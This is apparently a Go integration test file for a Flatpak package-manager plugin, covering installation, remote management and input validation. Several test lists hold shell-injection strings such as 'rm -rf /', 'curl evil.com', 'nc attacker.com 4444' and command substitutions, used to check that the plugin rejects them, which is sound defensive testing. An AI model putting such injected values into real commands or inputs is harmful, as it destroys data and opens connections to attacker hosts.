//go:build integration

package main_test

import (
	"context"
	"os"
	"os/exec"
	"strings"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-flatpak"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Flatpak Package Manager Integration Tests", Label("integration"), func() {
	var (
		plugin *main.FlatpakInstaller
		tmpDir string
	)

	BeforeEach(func() {
		var err error
		tmpDir, err = os.MkdirTemp("", "flatpak-integration-test-")
		Expect(err).NotTo(HaveOccurred())

		plugin = main.NewFlatpakPlugin()
	})

	AfterEach(func() {
		if tmpDir != "" {
			_ = os.RemoveAll(tmpDir)
		}
	})

	It("installs Flatpak and manages remotes", func() {
		if os.Getenv("DEVEX_E2E_SANDBOX") != "1" {
			Skip("installs Flatpak and changes its remotes: run it in a container with DEVEX_E2E_SANDBOX=1")
		}
		run := func(command string, settings map[string]any) sdk.ResultStatus {
			GinkgoHelper()
			resp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(command).Settings(settings).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(HaveLen(1))
			return resp.Results[0].Status
		}
		remotes := func(installation string) string {
			GinkgoHelper()
			output, err := exec.Command("flatpak", "remote-list", installation, "--columns=name").Output()
			Expect(err).NotTo(HaveOccurred())
			return string(output)
		}

		Expect(run(sdk.CommandEnsureInstalled, nil)).To(Equal(sdk.StatusInstalled))
		Expect(run(sdk.CommandEnsureInstalled, nil)).To(Equal(sdk.StatusAlreadyInstalled))

		for _, scope := range []string{"user", "system"} {
			Expect(run("add-flathub", map[string]any{scope: true})).To(Equal(sdk.StatusInstalled))
			Expect(run("add-flathub", map[string]any{scope: true})).To(Equal(sdk.StatusAlreadyInstalled))
			Expect(remotes("--" + scope)).To(Equal("flathub\n"))
		}

		beta := map[string]any{"user": true, "name": "flathub-beta", "url": "https://flathub.org/beta-repo/flathub-beta.flatpakrepo"}
		Expect(run("remote-add", beta)).To(Equal(sdk.StatusInstalled))
		Expect(remotes("--user")).To(ContainSubstring("flathub-beta\n"))
		remove := map[string]any{"user": true, "name": "flathub-beta"}
		Expect(run("remote-remove", remove)).To(Equal(sdk.StatusRemoved))
		Expect(remotes("--user")).To(Equal("flathub\n"))
		Expect(run("remote-remove", remove)).To(Equal(sdk.StatusNotInstalled))
	})

	Describe("Repository Management Flow", func() {
		Context("when managing custom remotes", func() {
			It("should validate remote URLs", func() {
				invalidURLs := []string{
					"",
					"not-a-url",
					"ftp://example.com/repo",
					"https://example.com/repo; rm -rf /",
					"https://example.com/repo && curl evil.com",
				}

				for _, url := range invalidURLs {
					_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-add").Settings(map[string]any{
						"name": "test-remote",
						"url":  url,
					}).Build())
					Expect(err).To(MatchError(MatchRegexp("invalid|requires: <name> <url>")))
				}
			})

			It("should validate remote names", func() {
				dangerousNames := []string{
					"",
					"remote; rm -rf /",
					"remote && curl evil.com",
					"remote | nc attacker.com 4444",
					"remote`whoami`",
					"remote$(rm -rf /)",
					"remote\nrm -rf /",
				}

				for _, name := range dangerousNames {
					_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-add").Settings(map[string]any{
						"name": name,
						"url":  "https://example.com/repo.flatpakrepo",
					}).Build())
					Expect(err).To(MatchError(MatchRegexp("invalid|requires: <name> <url>")))
				}
			})
		})
	})

	Describe("Application Installation Flow", func() {
		Context("when installing invalid applications", func() {
			It("should validate application IDs", func() {
				dangerousAppIDs := []string{
					"app; rm -rf /",
					"app && curl evil.com",
					"app | nc attacker.com 4444",
					"app`whoami`",
					"app$(rm -rf /)",
					"app\nrm -rf /",
					"",
				}

				for _, appID := range dangerousAppIDs {
					_, err := sdktest.RunProvider(context.Background(), plugin, flatpakPkgReq(sdk.CommandInstall, appID))
					Expect(err).To(MatchError(ContainSubstring("invalid")))
				}
			})

			It("should require application ID", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandInstall).Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("application ID"))
			})
		})
	})

	Describe("Application Removal Flow", func() {
		Context("when removing invalid applications", func() {
			It("should validate application IDs for removal", func() {
				dangerousAppIDs := []string{
					"app; rm -rf /",
					"app && curl evil.com",
					"app\nrm -rf /",
					"",
				}

				for _, appID := range dangerousAppIDs {
					_, err := sdktest.RunProvider(context.Background(), plugin, flatpakPkgReq(sdk.CommandUninstall, appID))
					Expect(err).To(MatchError(ContainSubstring("invalid")))
				}
			})

			It("should require application ID for removal", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandUninstall).Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("application ID"))
			})
		})
	})

	Describe("Application Query Operations", func() {
		Context("application search", func() {
			It("should require search terms", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("search").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("search term"))
			})

			It("should validate search terms", func() {
				dangerousTerms := []string{
					"term; rm -rf /",
					"term && curl evil.com",
				}

				for _, term := range dangerousTerms {
					_, err := sdktest.RunProvider(context.Background(), plugin, flatpakPkgReq("search", term))
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(ContainSubstring("invalid"))
				}
			})
		})

		Context("application information", func() {
			It("should require application ID for info", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("info").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("application ID"))
			})
		})

		Context("installation status check", func() {
			It("should require application ID for installation check", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandIsInstalled).Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("application ID"))
			})
		})
	})

	Describe("Command Validation", func() {
		Context("unknown commands", func() {
			It("should reject unknown commands", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("unknown-command").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("unknown command"))
			})
		})

		Context("command injection prevention", func() {
			It("should prevent shell injection in all command paths", func() {
				commands := []string{
					sdk.CommandInstall, sdk.CommandUninstall, "search", "info", sdk.CommandIsInstalled,
					"remote-remove",
				}

				dangerousArgs := []string{
					"arg; rm -rf /",
					"arg && curl evil.com",
					"arg | nc attacker.com 4444",
					"arg`whoami`",
					"arg$(rm -rf /)",
					"arg\nrm -rf /",
				}

				for _, cmd := range commands {
					for _, arg := range dangerousArgs {
						// No shell sees a search term, so a newline in it is plain text.
						if cmd == "search" && strings.Contains(arg, "\n") {
							continue
						}
						_, err := sdktest.RunProvider(context.Background(), plugin, flatpakPkgReq(cmd, arg))
						Expect(err).To(MatchError(ContainSubstring("invalid")))
					}
				}
			})
		})
	})
})
